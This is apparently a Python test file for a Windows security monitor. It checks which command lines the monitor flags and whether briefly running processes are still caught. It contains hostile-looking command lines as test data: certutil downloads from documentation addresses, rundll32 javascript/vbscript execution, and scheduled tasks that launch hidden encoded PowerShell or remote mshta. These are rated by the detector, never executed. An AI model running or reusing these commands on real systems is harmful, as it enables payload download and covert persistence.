# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""The check of how Windows' own tools are started: which command lines are reported, and that a tool that is gone after some
milliseconds is still noticed. The command lines below are only rated as text, never run; their addresses are
documentation addresses. What these tests do start is harmless (cmd.exe waiting for a line of input)."""
import os
import subprocess
import threading
import time
import unittest
from unittest import mock

from tests import _env
import elevate as V
import engine as E
import protect as P
import syscheck as S

SYS32 = os.path.join(os.environ.get('SystemRoot', r'C:\Windows'), 'System32')


def rate(cmd):
    r = E.new_result('process')
    E.analyze_command(r, cmd)
    E.finalize(r)
    return r


def finding(cmd, signer='', **more):
    """Level of the finding about this command line, or None."""
    name = cmd.split()[0].strip('"').rsplit('\\', 1)[-1]
    p = dict({'pid': 99999, 'ppid': 99998, 'name': name if name.endswith('.exe') else name + '.exe',
              'path': os.path.join(SYS32, name), 'cmd': cmd}, **more)
    who = {'pid': 99998, 'name': 'tool.exe', 'path': r'C:\Tools\tool.exe', 'signer': signer}
    with mock.patch.object(S, 'launcher', return_value=(who, 'tool.exe')):
        out = [f for f in S.check_process(p, {99999: p}) if 'command' in f['title']]
    return out[0]['level'] if out else None


class Reported(unittest.TestCase):
    def test_certutil_downloads(self):
        for cmd in (r'certutil -urlcache -split -f http://203.0.113.5/a.bin a.bin',
                    r'certutil.exe /urlcache /f https://files.example.com/a.txt C:\Users\Public\a.txt',
                    r'certutil -f https://files.example.com/a.txt a.txt -urlcache',
                    r'certutil -verifyctl -split -f http://files.example.com/x.bin',
                    r'"C:\Windows\System32\certutil.exe" "-urlcache" -f "http://files.example.com/a" a.txt',
                    'certutil \u2013urlcache \u2013f http://files.example.com/a a.txt',       # certutil takes this dash too
                    'certutil -urlcache ' + '-f ' * 400 + 'http://files.example.com/a a.txt'):
            self.assertIn(finding(cmd), ('medium', 'high'), cmd[:120])

    def test_certutil_everyday_uses_are_not(self):
        for cmd in (r'certutil -hashfile C:\Users\me\Downloads\setup.exe SHA256', 'certutil -urlcache * delete',
                    'certutil -urlcache', 'certutil -urlcache http://crl.example.com/a.crl delete',
                    'certutil -urlcache "http://crl.example.com/a.crl" delete',
                    'certutil -decode a.b64 a.zip', 'certutil -addstore root my.cer', 'certutil -generateSSTFromWU roots.sst',
                    'certutil -verify -urlfetch site.cer', 'certutil -dump http.cer',
                    'certutil -urlcache -f http://ctldl.windowsupdate.com/msdownload/update/v3/static/trustedr/en/authrootstl.cab a.cab'):
            self.assertIsNone(finding(cmd), cmd)
        # only that one Microsoft address, not one that merely starts or continues like it
        for host in ('ctldl.windowsupdate.com.example.net/', 'ctldl.windowsupdate.com@203.0.113.5/', 'xctldl.windowsupdate.com/'):
            self.assertIsNotNone(finding(f'certutil -urlcache -f http://{host}a a.txt'), host)

    def test_script_code_through_rundll32(self):
        for cmd in (r'rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";alert(1)', 'rundll32 vbscript:"x"',
                    'rundll32.exe mshtml,RunHTMLApplication "x"', 'rundll32 "JavaScript:x"',
                    r'"C:\Windows\SysWOW64\rundll32.exe" javascript:x'):
            self.assertEqual(finding(cmd), 'high', cmd)
        for cmd in ('rundll32.exe shell32.dll,Control_RunDLL desk.cpl', 'rundll32 user32.dll,LockWorkStation',
                    'rundll32 url.dll,FileProtocolHandler https://example.com/javascript/page',
                    r'rundll32.exe C:\Windows\System32\shell32.dll,OpenAs_RunDLL C:\Users\me\javascript.js',
                    r'rundll32 printui.dll,PrintUIEntry /in /n \\srv\p', r'rundll32 C:\Users\me\AppData\Local\App\app.dll,Start',
                    r'%windir%\system32\rundll32.exe Startupscan.dll,SusRunTask'):
            self.assertIsNone(finding(cmd), cmd)

    def test_tasks_that_start_risky_commands(self):
        for cmd in ('schtasks /create /tn Updater /tr "powershell -w hidden -enc ZQB2AGkA" /sc onlogon',
                    'schtasks -create -tn Updater -tr "powershell -w hidden -enc ZQB2AGkA" -sc onlogon',
                    r'"C:\WINDOWS\system32\schtasks.exe" /f /create /tn U /tr "powershell -w hidden -enc ZQB2AGkA" /sc onlogon',
                    'schtasks /change /tn U /tr "powershell -w hidden -enc ZQB2AGkA"',
                    'schtasks /create /tn U /tr "mshta http://203.0.113.5/a.hta" /sc minute',
                    r'schtasks /create /tn U /sc onlogon /tr "wscript.exe C:\Users\me\AppData\Local\Temp\a.vbs"',
                    r'schtasks /create /tn U /sc onlogon /tr "powershell -ep bypass -w hidden -file C:\Users\Public\a.ps1"'):
            self.assertIn(finding(cmd), ('medium', 'high'), cmd)

    def test_ordinary_tasks_are_not(self):
        for cmd in ('schtasks /query /fo LIST /v', 'schtasks /delete /tn Updater /f', 'schtasks /run /tn Updater',
                    r'schtasks /create /tn Backup /tr "powershell -File C:\scripts\backup.ps1" /sc daily',
                    r'schtasks /create /tn Backup /tr "powershell -NoProfile -WindowStyle Hidden -File C:\scripts\backup.ps1" /sc daily',
                    r'schtasks /create /xml C:\Users\me\AppData\Local\Temp\t.xml /tn App',
                    r'schtasks /create /f /tn "App Update" /tr "\"C:\Users\me\AppData\Local\App\update.exe\" --silent" /sc hourly',
                    'schtasks /create /tn Reboot /tr "shutdown /r /t 0" /sc weekly',
                    r'schtasks /create /tn Notes /tr "wscript.exe C:\Tools\notes.vbs" /sc onlogon'):
            self.assertIsNone(finding(cmd), cmd)

    def test_whole_path_in_quotes_is_rated_like_the_plain_name(self):
        for tail in (r'mshta.exe{} http://203.0.113.5/a.hta', r'schtasks.exe{} /create /tn U /tr "cmd /c a.bat"'):
            quoted, plain = rate('"C:\\Windows\\System32\\' + tail.format('"')), rate(tail.format(''))
            self.assertEqual(quoted['score'], plain['score'])
            self.assertGreater(plain['score'], 0)

    def test_a_reason_counts_once(self):
        r = rate(r'"C:\Windows\System32\schtasks.exe" /create /tn U /tr "schtasks /create /tn V /tr cmd"')
        self.assertEqual([x[0] for x in r['reasons']], [12])

    def test_a_trusted_launcher_does_not_excuse_them(self):
        self.addCleanup(S.set_trusted_launchers, '')
        S.set_trusted_launchers('Example Tools, Inc.')
        self.assertEqual(finding('certutil -urlcache -f https://files.example.com/a a.txt', 'Example Tools, Inc.'), 'medium')
        self.assertEqual(finding('rundll32 javascript:x', 'Example Tools, Inc.'), 'high')

    def test_files_that_mention_them_are_rated_as_before(self):
        d = _env.work_dir('mention')
        p = os.path.join(d, 'notes.ps1')
        with open(p, 'w', encoding='utf-8') as f:
            f.write('# rundll32 vbscript: is an old trick\r\nWrite-Output "schtasks -create is another"\r\n')
        r = E.analyze_file(p)
        E.finalize(r)
        self.assertEqual(r['level'], 'low', r['reasons'])

    def test_long_commands_are_quick(self):
        t = time.time()
        for part in ('certutil -urlcache ', 'http://a ', '"\\', 'schtasks /create /tr \\temp\\', 'http://' + 'a' * 5000, '"a\\' * 9,
                     'rundll32 '):
            rate((part * 40000)[:32767])
        self.assertLess(time.time() - t, 20)


class ShortLived(unittest.TestCase):
    """cmd.exe waiting for a line of input stands in for a tool that ends at once: the test decides when it ends."""

    def watch(self):
        w = P.CommandWatch(lambda: True, threading.Event())
        w.look()                                            # what runs already
        return w

    def start(self, word='ellis-test'):
        c = subprocess.Popen([os.path.join(SYS32, 'cmd.exe'), '/d', '/c', 'set', '/p', word + '='], stdin=subprocess.PIPE,
                             stdout=subprocess.DEVNULL, creationflags=E.NOWIN)
        self.addCleanup(c.stdout.close if c.stdout else lambda: None)
        self.addCleanup(self.end, c)
        return c

    @staticmethod
    def end(c):
        if c.stdin and not c.stdin.closed:
            c.stdin.close()
        c.wait(20)

    def noted(self, w, c):
        for _ in range(20):
            w.look()
            got = [(p, q) for p, q in w.take() if p['pid'] == c.pid]
            if got:
                return got[0]
            time.sleep(0.02)
        self.fail('not noted')

    def monitor(self, w):
        m = P.Monitor.__new__(P.Monitor)
        m.settings, m.checked_exes, m.known_pids, m.commands, m.said = {}, {}, set(), w, []
        m.say = lambda level, title, detail='', *a, **k: m.said.append((level, title, detail))
        return m

    def risky(self):
        """Makes the harmless command count as risky."""
        rule = (45, 'the word of this test', E.Near('ellis-test', (300, 'any'), '='))
        p = mock.patch.object(E, 'COMMAND_RULES', E.COMMAND_RULES + [rule])
        p.start()
        self.addCleanup(p.stop)

    def test_command_and_parents_are_noted(self):
        w = self.watch()
        c = self.start()
        p, parents = self.noted(w, c)
        self.assertEqual((p['name'].lower(), p['ppid']), ('cmd.exe', os.getpid()))
        self.assertIn('ellis-test', p['cmd'])
        self.assertIn(os.getpid(), parents)
        self.assertEqual(p['born'], S.proc_created(c.pid))
        w.look()
        self.assertFalse([1 for q, _ in w.take() if q['pid'] == c.pid], 'noted twice')

    def test_judged_after_it_ended(self):
        self.risky()
        w = self.watch()
        c = self.start()
        note = self.noted(w, c)
        self.end(c)
        w.notes.append(note)
        m = self.monitor(w)
        m.judge_commands({})
        m.judge_commands({})                                # Ellis's own children wait one round
        self.assertEqual([x[0] for x in m.said], ['high'], m.said)
        self.assertIn(os.path.basename(S.proc_facts(os.getpid())['name']), m.said[0][2])       # who started it
        m.judge_commands({})
        self.assertEqual(len(m.said), 1)

    def test_own_helper_is_not_reported_even_after_it_ended(self):
        self.risky()
        w = self.watch()
        c = self.start()
        note = self.noted(w, c)
        m = self.monitor(w)
        w.notes.append(note)
        m.judge_commands({})                                # noticed before Ellis had written it down
        V.OWN_CHILDREN.add(c)
        self.addCleanup(V.OWN_CHILDREN.discard, c)
        self.end(c)
        m.judge_commands({})
        self.assertEqual(m.said, [])
        self.assertTrue(V.own_child(c.pid, note[0]['born']))
        self.assertFalse(V.own_child(c.pid))                # by its number alone: may be another program by now
        self.assertFalse(V.own_child(c.pid, note[0]['born'] + 1))
        with mock.patch.object(V, 'OWN_KEEP', -1):
            self.assertFalse(V.own_child(c.pid, note[0]['born']))
        self.assertNotIn(c, V.OWN_CHILDREN)

    def test_own_administrator_script_is_not_reported(self):
        # (verb='open': the same start without the administrator prompt)
        with mock.patch.object(V, '_own_admin', {}) as own:
            self.assertEqual(V.run_as_admin('exit 7', wait=60, verb='open'), ('done', 7))
            (pid, born), = own.items()
            self.assertTrue(born)
            p = {'pid': pid, 'ppid': 4, 'name': 'powershell.exe', 'path': V.powershell_exe(), 'born': born,
                 'cmd': 'powershell.exe ' + V.parameters('exit 7')}
            self.assertEqual(S.check_process(p, {}), [])
            self.assertEqual([f['level'] for f in S.check_process(dict(p, born=born + 1), {})], ['medium'])
            with mock.patch.object(V, '_pid_born', return_value=born):          # still open, asked about by number only
                self.assertTrue(V.own_child(pid))
            with mock.patch.object(V, '_pid_born', return_value=None):
                self.assertFalse(V.own_child(pid))

    def test_slow_check_does_not_judge_it_again(self):
        self.risky()
        w = self.watch()
        c = self.start()
        w.notes.append(self.noted(w, c))
        w.notes[0][0]['ppid'] = 4                           # not Ellis's own child: judged in the first round
        m = self.monitor(w)
        row = {c.pid: {'pid': c.pid, 'ppid': 4, 'name': 'cmd.exe', 'path': '', 'cmd': ''}}
        with mock.patch.object(S, 'list_processes', return_value=row):
            m.poll_processes()
            self.assertEqual(len(m.said), 1, m.said)
            m.said.clear()
            # and without a note the slow check still does it
            m.known_pids, w.notes, m.ran, m.said_why = set(), type(w.notes)(), None, None
            m.poll_processes()
        self.assertEqual(len(m.said), 1, m.said)

    def test_same_command_many_times_is_judged_once(self):
        w = self.watch()
        for i in range(300):
            w.notes.append(({'pid': 90000 + i, 'ppid': 4, 'name': 'cmd.exe', 'path': r'C:\Windows\System32\cmd.exe',
                             'cmd': 'cmd /c exit', 'born': 1}, {}))
        with mock.patch.object(S, 'check_process', return_value=[]) as f:
            self.monitor(w).judge_commands({})
        self.assertEqual(f.call_count, 1)

    def test_program_still_being_set_up_is_asked_again(self):
        w = P.CommandWatch(lambda: True, threading.Event())
        w.pids = mock.Mock(side_effect=[[4], [4, 8], [4, 8], [4, 8]])
        row = {'pid': 8, 'ppid': 4, 'name': 'cmd.exe', 'path': r'C:\Windows\System32\cmd.exe', 'cmd': '', 'born': 1}
        with mock.patch.object(S, 'proc_facts', side_effect=[row, dict(row, cmd='cmd /c exit')]), \
                mock.patch.object(S, 'proc_parents', return_value={}):
            for _ in range(4):
                w.look()
        self.assertEqual([p['cmd'] for p, _ in w.take()], ['cmd /c exit'])

    def test_too_many_are_counted_and_said(self):
        w = P.CommandWatch(lambda: True, threading.Event())
        w.MAX, w.pids = 3, mock.Mock(side_effect=[[], list(range(8, 48, 4))])
        with mock.patch.object(S, 'proc_facts', side_effect=lambda pid, want_cmd=True: {
                'pid': pid, 'ppid': 4, 'name': 'cmd.exe', 'path': r'C:\Windows\System32\cmd.exe', 'cmd': f'cmd /c {pid}', 'born': 1}), \
                mock.patch.object(S, 'proc_parents', return_value={}):
            w.look()
            w.look()
        self.assertEqual((len(w.notes), w.lost), (3, 7))
        with mock.patch.object(P, 'log_event') as log:
            self.monitor(w).judge_commands({})
        self.assertIn('7 started commands were not checked', log.call_args[0][1])
        self.assertEqual(w.lost, 0)

    def test_a_failing_look_is_shown_in_the_status(self):
        stop = threading.Event()
        w = P.CommandWatch(lambda: True, stop)
        w.pids = mock.Mock(side_effect=OSError('no list'))
        w.start()
        for _ in range(200):
            if w.error:
                break
            time.sleep(0.02)
        stop.set()
        w.join(10)
        m = self.monitor(w)
        with mock.patch.object(S, 'list_processes', return_value={}), self.assertRaises(P.PartlyWorking) as e:
            m.poll_processes()
        self.assertIn('no list', str(e.exception))

    def test_it_looks_as_often_as_it_says(self):
        stop, n = threading.Event(), [0]
        w = P.CommandWatch(lambda: True, stop)
        w.look = lambda: n.__setitem__(0, n[0] + 1)
        w.start()
        time.sleep(0.5)
        stop.set()
        w.join(5)
        self.assertGreater(n[0], 25)                # 50 on a quiet PC; waiting for the clock of Windows it was 16

    def test_switched_off_it_does_not_look(self):
        stop = mock.Mock()
        stop.is_set.side_effect = [False, False, True]
        w = P.CommandWatch(lambda: False, stop)
        w.pids, w.known = mock.Mock(), {4}
        w.run()
        w.pids.assert_not_called()
        self.assertIsNone(w.known)                          # switched on again, it starts with what runs then
        self.assertEqual(stop.wait.call_args[0], (1.0,))

    def test_thread_is_started_again(self):
        m = P.Monitor.__new__(P.Monitor)
        m.settings, m.stop_ev = {'rt_processes': False}, threading.Event()
        m.script_ready, m.script_starts, m.awaited = threading.Event(), [], []      # (its helper that reads scripts starts too)
        m.commands = mock.Mock()
        m.commands.is_alive.return_value = False
        with mock.patch.object(P, 'log_event') as log:
            m.keep_watching_commands()
        self.assertTrue(m.commands.is_alive())
        self.assertIn('started again', log.call_args[0][1])
        first = m.commands
        m.keep_watching_commands()
        self.assertIs(m.commands, first)
        m.stop_ev.set()
        first.join(10)
        self.assertFalse(first.is_alive())
        m.keep_watching_commands()
        self.assertIs(m.commands, first)                    # not while Ellis stops


class StartUp(unittest.TestCase):
    def test_start_up_entry_with_script_code_in_rundll32_is_high(self):
        entry = {'run:x': ('Run key (you)', 'x', 'rundll32.exe vbscript:"x"'),
                 'run:y': ('Run key (you)', 'y', r'rundll32.exe C:\Windows\System32\shell32.dll,Control_RunDLL')}
        with mock.patch.object(S, 'autostart_entries', return_value=entry):
            out = {f['title']: f['level'] for f in S.audit_persistence() if 'starts a command tool' in f['title']}
        self.assertEqual(sorted(out.values()), ['high', 'medium'], out)


if __name__ == '__main__':
    unittest.main()
